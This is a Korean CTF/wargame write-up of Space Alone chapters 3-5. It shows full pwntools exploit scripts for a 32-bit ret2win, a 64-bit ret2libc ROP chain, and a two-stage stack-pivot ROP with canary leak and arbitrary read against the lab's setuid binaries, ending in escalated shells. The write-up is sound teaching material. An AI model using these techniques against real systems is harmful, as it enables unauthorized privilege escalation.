---
title: "Space Alone Write-up (2): Chapter 3-5 — Stack BOF, 64비트 ROP, 그리고 pop 가젯 없는 ROP"
date: "2026-12-08"
category: "CTF/Wargame"
tags: [Pwnable, CTF, ROP, ret2libc, Canary, pwntools, LOB, Space Alone]
difficulty: "Intermediate"
readTime: "16 min read"
summary: "Space Alone Chapter 3-5 풀이. Chapter 3은 shell()로의 ret2win(저장된 ebx 때문에 오프셋이 24가 아니라 28), Chapter 4는 &read 릭 + 내장 가젯으로 execve ROP(오프셋 88), 그리고 Chapter 5는 pop 가젯이 단 하나도 없는 바이너리에서 printStatus의 [rbp-8] 임의읽기로 libc를 흘리고, 스택 피벗 2-stage ROP로 셸을 따낸 과정 — 가젯 기근과 돌파구를 전부 기록한다."
---

[1편(Chapter 1-2)](/writeups/space-alone-ch1-2/)에 이어진다. 환경·진행 방식(setuid 체인, `status`/`next`)은 1편을 참고. 이번 편은 **ret2win → 64비트 ROP → pop 가젯 없는 ROP**로 난이도가 가파르게 올라간다. 특히 Chapter 5는 지금까지 푼 것 중 압도적으로 어려웠다.

> 챕터별 계정/바이너리: Chapter 3 `Breaking_Through_for_Survival` / `stage3`, Chapter 4 `Scavening_for_Survival` / `stage4`, Chapter 5 `The_Alarm_of_Hope` / `ips`.
> 스포일러 방지를 위해 각 챕터 비밀번호는 캡처·본문에서 전부 제외했다.

---

## Chapter 3 — Breaking_Through_for_Survival (Stack BOF / ret2win)

![Chapter 3 홈: stage3가 setuid이고 소유자가 다음 계정(Scavening_for_Survival)이다. 소스 stage3.c도 읽을 수 있다](/writeups/sa-ch3-files.png)

### 소스 분석

`stage3.c`는 메뉴 기반 "Armory Management System"이다. 핵심은 두 가지다.

```c
int check_value = 0;

void shell() {                 // ← 승리 함수
    check_value = 1;
    printf("You Open the Armory Door!\n\n");
    system("/bin/sh");
}

void Open_Door() {
    char password[20];
    printf("Enter Password : ");
    scanf("%s", password);     // ← 길이 제한 없는 입력 = 스택 오버플로우
}
```

컴파일 플래그: `gcc -m32 -fno-stack-protector -mpreferred-stack-boundary=2 -z execstack -no-pie`. **No canary, No PIE** → `shell()` 주소가 고정이고 카나리도 없으니, `Open_Door()`의 리턴 주소를 `shell()`로 덮기만 하면 끝나는 전형적인 **ret2win**이다.

### 함정 — 오프셋은 24가 아니라 28

`password[20]` + saved EBP(4) = 24바이트라고 성급히 계산하면 틀린다. 디스어셈을 보면:

```asm
Open_Door:
    push   %ebp
    mov    %esp,%ebp
    push   %ebx                 ; ← saved ebx가 ebp-4에 추가로 끼어든다
    sub    $0x14,%esp           ; 20바이트
    ...
    lea    -0x18(%ebp),%eax     ; password 버퍼 = ebp-0x18
```

버퍼가 `ebp-0x18`(= ebp-24)에 있고, `push %ebx` 때문에 **버퍼와 saved EBP 사이에 saved ebx(4바이트)가 끼어 있다.** 따라서 리턴 주소까지의 거리는 `0x18 + 4 = 28`바이트다. 실제로 오프셋 24로 돌렸을 때는 `ret`이 엉뚱한 곳으로 튀어 셸이 안 떴고, 디스어셈으로 `lea -0x18(%ebp)`를 확인한 뒤 28로 고치자 바로 뚫렸다.

### 익스플로잇

```python
from pwn import *
context.arch = 'i386'
e = ELF('./stage3')
p = process('./stage3', stdin=PTY, stdout=PTY)

payload = b'A'*28 + p32(e.symbols['shell'])   # pwntools가 shell 주소 자동 해석
p.sendlineafter(b'Select Menu : ', b'5')       # [5] Open Door
p.sendlineafter(b'Enter Password : ', payload)
p.interactive()
```

메뉴 `5`(Open Door) → 비밀번호 입력에서 오버플로우 → `Open_Door` 리턴을 `shell()`로. `system("/bin/sh")`는 이 VM에서 권한을 떨어뜨리지 않아 그대로 상승된 셸을 준다.

![stage3 익스 실행 → "You Open the Armory Door!" 후 uid가 Scavening_for_Survival(504)로 상승했다](/writeups/sa-ch3-shell.png)

---

## Chapter 4 — Scavening_for_Survival (64비트 Basic ROP)

![Chapter 4 홈: stage4가 setuid이고 소유자가 다음 계정(The_Alarm_of_Hope)이다](/writeups/sa-ch4-files.png)

여기서부터 **64비트**다.

### 소스 분석

```c
char MasterKey[16] = "/bin/sh";

void gadget() {                 // ← 친절하게 가젯을 박아뒀다
    asm("pop %rdi; ret");
    asm("pop %rsi; pop %r15; ret");
    asm("pop %rdx; ret");
}

int main(...) {
    char buf[0x40]={};
    ...
    else if(select == 2) {
        ...
        printf("Address of freezer warehouse : %p\n", &read);  // ← libc 릭 제공
        read(0, buf, 0x400);    // buf는 0x40인데 0x400 읽음 = 오버플로우
    }
    write(1, buf, sizeof(buf));
}
```

`checksec`: **amd64, NX enabled, No PIE, No canary.** NX가 켜져 셸코드는 못 쓰고 **ROP**를 해야 한다. 그런데 친절하게도 (1) `&read`를 `%p`로 흘려 **libc 베이스를 계산할 릭**을 주고, (2) `gadget()` 함수에 `pop rdi` / `pop rsi; pop r15` / `pop rdx`를 박아놨다. `randomize_va_space=2`라 ASLR이 켜져 있어 릭이 필수다.

### 함정 — 오프셋은 72가 아니라 88

`buf[0x40]`이니 `0x40 + 8 = 72`로 생각했는데 틀렸다. 디스어셈을 보면:

```asm
main:
    sub    $0x60,%rsp
    movq   $0x0,-0x50(%rbp)     ; buf 시작
    ... (8개 qword 제로초기화)
    movq   $0x0,-0x18(%rbp)     ; buf 끝  (-0x50 ~ -0x11 = 0x40)
    lea    -0x4(%rbp),%rax      ; select(int)는 rbp-0x4
```

버퍼가 `rbp-0x40`이 아니라 **`rbp-0x50`**에 있다(패딩 때문). 리턴 주소까지 `0x50 + 8 = 88`바이트. 72로 돌렸을 때는 `write`가 'A'*64를 그대로 뱉고 **SIGSEGV**(리턴 주소에 `0x4141...`)가 났고, 88로 고치자 통과했다.

### 익스플로잇

```python
from pwn import *
context.arch = 'amd64'
e = ELF('./stage4')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')
rop = ROP(e)
pop_rdi     = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rsi_r15 = rop.find_gadget(['pop rsi', 'pop r15', 'ret'])[0]
pop_rdx     = rop.find_gadget(['pop rdx', 'ret'])[0]

p = process('./stage4')
p.sendlineafter(b'Choose the display stand : ', b'2')
p.recvuntil(b'Address of freezer warehouse : ')
leak = int(p.recvline().strip(), 16)
libc.address = leak - libc.symbols['read']    # read 릭 → libc 베이스

binsh  = next(libc.search(b'/bin/sh'))
execve = libc.symbols['execve']
payload  = b'A' * 88
payload += p64(pop_rdi) + p64(binsh)
payload += p64(pop_rsi_r15) + p64(0) + p64(0)
payload += p64(pop_rdx) + p64(0)
payload += p64(execve)                         # execve("/bin/sh", 0, 0)
p.sendlineafter(b'Please select the quantity of the item : ', payload)
p.interactive()
```

`system` 대신 **`execve`**를 택한 건 setuid 권한을 확실히 유지하기 위해서다(어떤 /bin/sh 구현이든 권한을 안 떨어뜨림). `uid=505(The_Alarm_of_Hope)`로 상승.

---

## Chapter 5 — The_Alarm_of_Hope (ips, "BOF + ROP")

README엔 담백하게 "BOF, ROP"라고 적혀 있지만, 이 바이너리는 지금까지 중 **압도적으로 변태적**이었다. `ips`(소스 `bcs.c`, Bunker Control System)는 인증 게이트 `IPS()`를 가진다.

### 취약점 세 가지

```c
struct auth { char username[50]; char passwd[50]; };   // sizeof = 100

int IPS() {
    char username[50];
    char passwd[50];
    struct auth *auth = malloc(sizeof(struct auth));
    strcpy(auth->username, "admin");
    generateRandomCode(auth->passwd, 50);              // /dev/random 50자리

    while (!accessGranted && count < 3) {
        read(0, username, sizeof(struct auth));         // 50버퍼에 100 읽음 = 오버플로우
        username[strcspn(username, "\n")] = '\0';
        read(0, passwd, sizeof(struct auth));           // 여기도 오버플로우
        passwd[strcspn(passwd, "\n")] = '\0';
        printf("\nYour account: %s\n", username);        // ← %s 릭
        if (!strncmp(passwd, auth->passwd, sizeof(auth)) && ...) { ... }  // sizeof(포인터)=8만 비교
    }
    ...
}
```

1. **스택 오버플로우:** `read(0, buf, sizeof(struct auth)=100)`을 50바이트 버퍼에 한다.
2. **`%s` 릭:** `read`는 널 종료를 안 하므로, `username`을 개행·널 없이 채우면 `strcspn`이 버퍼 뒤 첫 널까지 넘어가고 `printf("%s")`가 **스택 인접 데이터(카나리·저장된 rbp)를 흘린다.**
3. **`sizeof(auth)` 버그:** `sizeof(포인터)=8`만 비교(부가 버그, 하지만 랜덤 비번은 결국 못 맞춤 → 인증 우회로는 셸을 못 얻음).

`checksec`: **Canary found, NX, No PIE, No RELRO.** 카나리가 있으니 릭이 필수고, No RELRO/No PIE가 뒤에서 열쇠가 된다.

### 스택 레이아웃과 두 개의 제약

```
rbp-0x94: count        rbp-0x88: auth 포인터(heap)
rbp-0x8c: accessGranted rbp-0x80: username[50]
rbp-0x08: canary        rbp-0x40: passwd[50]
                        rbp+0x08: return address
```

- **카나리 LSB는 0x00**이라 `%s`가 거기서 멈춘다. 그래서 passwd 오버플로우로 카나리 LSB를 비널 바이트로 덮어(부분 덮어쓰기), `%s`가 **카나리[1:7] + saved rbp**까지 흘리게 한다.
- `read(..., 100)` **100바이트 제한** 때문에 passwd(rbp-0x40)에서 리턴 주소(rbp+8)까지 72바이트를 쓰고 나면 **ROP 공간이 3슬롯뿐**이다. 바로 ret2libc가 안 되고 **스택 피벗**이 강제된다.

### 가젯 기근 — 그리고 README가 안 알려준 것

ROPgadget으로 뒤져보니 충격적이었다. **`pop rdi`/`pop rsi`/`pop rdx`/`pop rax`가 하나도 없고 `syscall`도 없다.** 쓸 수 있는 건 사실상 `pop rbp; ret`, `leave; ret`, `mov rdi, rax; call ...`, `call rax`, `jmp rax`뿐. `pop rdi`가 없으면 인자(rdi)를 못 넣으니 `system`도 `puts` 릭도 막힌다.

돌파구는 세 가지를 발견하면서 열렸다.

1. **`system@plt`가 존재한다.** 소스엔 `system` 호출이 없는데도 릴로케이션 테이블에 `system@GLIBC` JUMP_SLOT(0x403ca0)이 있다. 즉 libc 릭 없이도 `system`을 부를 수 있다(인자만 넣으면).
2. **`printStatus`는 `[rbp-8]`을 status 포인터로 써서 `%s`로 출력한다.** 그리고 우리는 `pop rbp`로 **rbp를 제어**할 수 있다. 프롤로그를 건너뛰고 `mov rax,[rbp-8]; add rax,0xc; printf("…%s", rax)` 지점(0x4014ab)으로 점프하면, `[rbp-8]`에 `puts@got`를 심어 **임의 번지의 문자열을 출력 = libc 릭**이 된다.
3. **libc를 알고 나면** libc 안의 `pop rdi; ret`를 쓸 수 있다 — 바이너리에 없는 가젯을 libc에서 빌려오는 것.

즉 "pop 가젯이 없다"는 벽은 **① printStatus 임의읽기로 libc를 흘리고 → ② libc 가젯으로 ret2libc**라는 2-stage로 우회한다. README의 "BOF, ROP"는 이 printStatus 트릭을 뜻했던 셈이다.

### DELTA 측정 — 피벗 목표 주소 계산

피벗은 username 버퍼로 할 건데, 그 절대 주소가 필요하다. `%s`가 흘리는 saved rbp(= main의 rbp)와 username 버퍼의 **고정 차이(DELTA)**를 복사본 gdb로 한 번 측정한다(setuid는 복사하면 디버깅 가능).

![복사본을 gdb로 띄워 IPS() 중단점에서 saved rbp와 username 버퍼 주소의 차이(DELTA)를 측정했다 — 결과는 0x110](/writeups/sa-ch5-gdb-delta.png)

`DELTA = 0x110` → `username = (릭한 saved rbp) - 0x110`.

### 2-stage 익스플로잇

피벗 메커니즘: 오버플로우로 `saved_rbp = username`, `ret = leave_ret`를 세팅하면 IPS 에필로그의 `leave; ret`이 rsp를 username 버퍼로 옮긴다. 그 버퍼에 심어둔 체인이 실행된다(passwd 오버플로우가 못 건드리는 앞쪽 64바이트 = 8슬롯 사용 가능).

- **Stage 1:** username 체인이 `pop rbp`로 rbp를 세팅 → `printStatus`의 `%s` 지점으로 점프 → **`puts@got` 내용(libc 주소) 출력** → `main` 복귀.
- **Stage 2:** libc 베이스를 알았으니 **libc의 `pop rdi; ret`** + `"/bin/sh"` + `system`으로 ret2libc.

각 stage는 인증 3회 실패 경로(30초 카운트다운)로 리턴을 트리거하므로 총 1분쯤 걸린다. 카나리는 프로세스 생애 동안 고정이라 각 IPS 호출마다 다시 흘려 재사용한다.

```python
from pwn import *
context.arch = "amd64"

e = ELF("./ips")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
puts_off    = libc.sym["puts"]
system_off  = libc.sym["system"]
binsh_off   = next(libc.search(b"/bin/sh\x00"))
pop_rdi_off = ROP(libc).find_gadget(["pop rdi", "ret"])[0]

leave_ret = 0x4013f5
pop_rbp   = 0x4012dd
ret_g     = 0x40101a
ps_leak   = 0x4014ab        # printStatus: mov rax,[rbp-8]; add rax,0xc; printf("%s")
fake_stat = 0x403c84        # +0xc = puts@got(0x403c90)
main      = 0x401a79
DELTA     = 0x110

def canary_leak(p):
    p.recvuntil(b"Username: "); p.send(b"A"*100)
    p.recvuntil(b"Password: "); p.send(b"B"*57)        # 카나리 LSB를 비널로 덮음
    p.recvuntil(b"Your account: ")
    d = p.recvline()[:-1]
    if len(d) < 134: return None, None
    return u64(b"\x00" + d[121:128]), u64(d[128:134].ljust(8, b"\x00")) - DELTA

def junk(p):
    p.recvuntil(b"Username: "); p.send(b"junk\n")
    p.recvuntil(b"Password: "); p.send(b"junk\n")

def overflow(p, canary, uname, chain):              # attempt 3: username=체인, passwd=피벗
    p.recvuntil(b"Username: "); p.send(chain.ljust(100, b"\x00"))
    pw = b"P"*56 + p64(canary) + p64(uname) + p64(leave_ret)
    p.recvuntil(b"Password: "); p.send(pw.ljust(100, b"Q"))

while True:
    p = process("./ips")
    try:
        c, u = canary_leak(p)
        if c is None: p.close(); continue
        # --- Stage 1: printStatus로 puts@got 릭 ---
        c1 = flat({0:p64(0), 8:p64(pop_rbp), 16:p64(u+40), 24:p64(ps_leak),
                   32:p64(fake_stat), 40:p64(0), 48:p64(main)})
        junk(p); overflow(p, c, u, c1)
        p.recvuntil(b"- Air Quality: ")
        base = u64(p.recvline()[:-1][:6].ljust(8, b"\x00")) - puts_off
        if base & 0xfff: p.close(); continue
        system  = base + system_off
        binsh   = base + binsh_off
        pop_rdi = base + pop_rdi_off
        # --- Stage 2: libc pop rdi로 ret2libc ---
        c2, u2 = canary_leak(p)
        if c2 is None: p.close(); continue
        c2c = flat({0:p64(0), 8:p64(pop_rdi), 16:p64(binsh), 24:p64(ret_g), 32:p64(system)})
        junk(p); overflow(p, c2, u2, c2c)
        p.recvuntil(b"3 incorrect code attempts")
        p.sendline(b"id")
        p.interactive()
        break
    except EOFError:
        p.close(); continue
```

> 삽질 하나: 처음엔 `libc.address`를 직접 세팅했는데, 재시도 루프에서 `libc.sym`이 이미 rebase된 값을 반환해 2회차부터 `libc=0x0` 같은 쓰레기가 나왔다. **오프셋을 미리 뽑아두고 `base`를 int로 따로 계산**하도록 고치니 깔끔해졌다.

![ex5.py 실행: stage1에서 libc base를 흘리고(0x7f33…), stage2 ret2libc로 셸 획득 → uid=506(Crisis_at_the_Vault)](/writeups/sa-ch5-shell.png)

`uid=506(Crisis_at_the_Vault)`. 한 방(attempt 1)에 떨어졌다.

---

## 이번 세 챕터에서 배운 것

- **오프셋은 소스가 아니라 디스어셈으로 센다.** `push %ebx`(Ch3)나 컴파일러 패딩으로 버퍼가 `rbp-0x50`에 놓이는 것(Ch4)처럼, 머릿속 계산은 매번 빗나갔다. `lea ...(%rbp)`를 직접 보는 게 정답이다.
- **가젯이 없다고 끝이 아니다.** Chapter 5처럼 `pop rdi`가 아예 없어도, (1) 임의읽기로 libc를 흘리고 (2) libc 가젯을 빌려오면 뚫린다. 바이너리의 "코드 조각"을 가젯으로만 보지 말고, `printStatus`의 `[rbp-8]` 같은 **기능**을 프리미티브로 재해석하는 게 핵심이었다.
- **No RELRO + `system@plt`의 존재**는 출제자가 깔아둔 길이다. 릴로케이션 테이블(`objdump -R`)을 먼저 보는 습관이 없었으면 한참 헤맸을 것이다.
- **릭 파싱은 환경 상태에 민감하다.** `%s`가 카나리 널 LSB에서 멈추는 것, 카운트다운 `\r` 스팸 사이에서 6바이트 포인터를 집어내는 것, pwntools `libc.address` rebase의 부작용 — 전부 사소하지만 익스를 조용히 망가뜨린다.

다음 편은 [3편(Chapter 6-10)](/writeups/space-alone-ch6-10/)으로 이어진다.
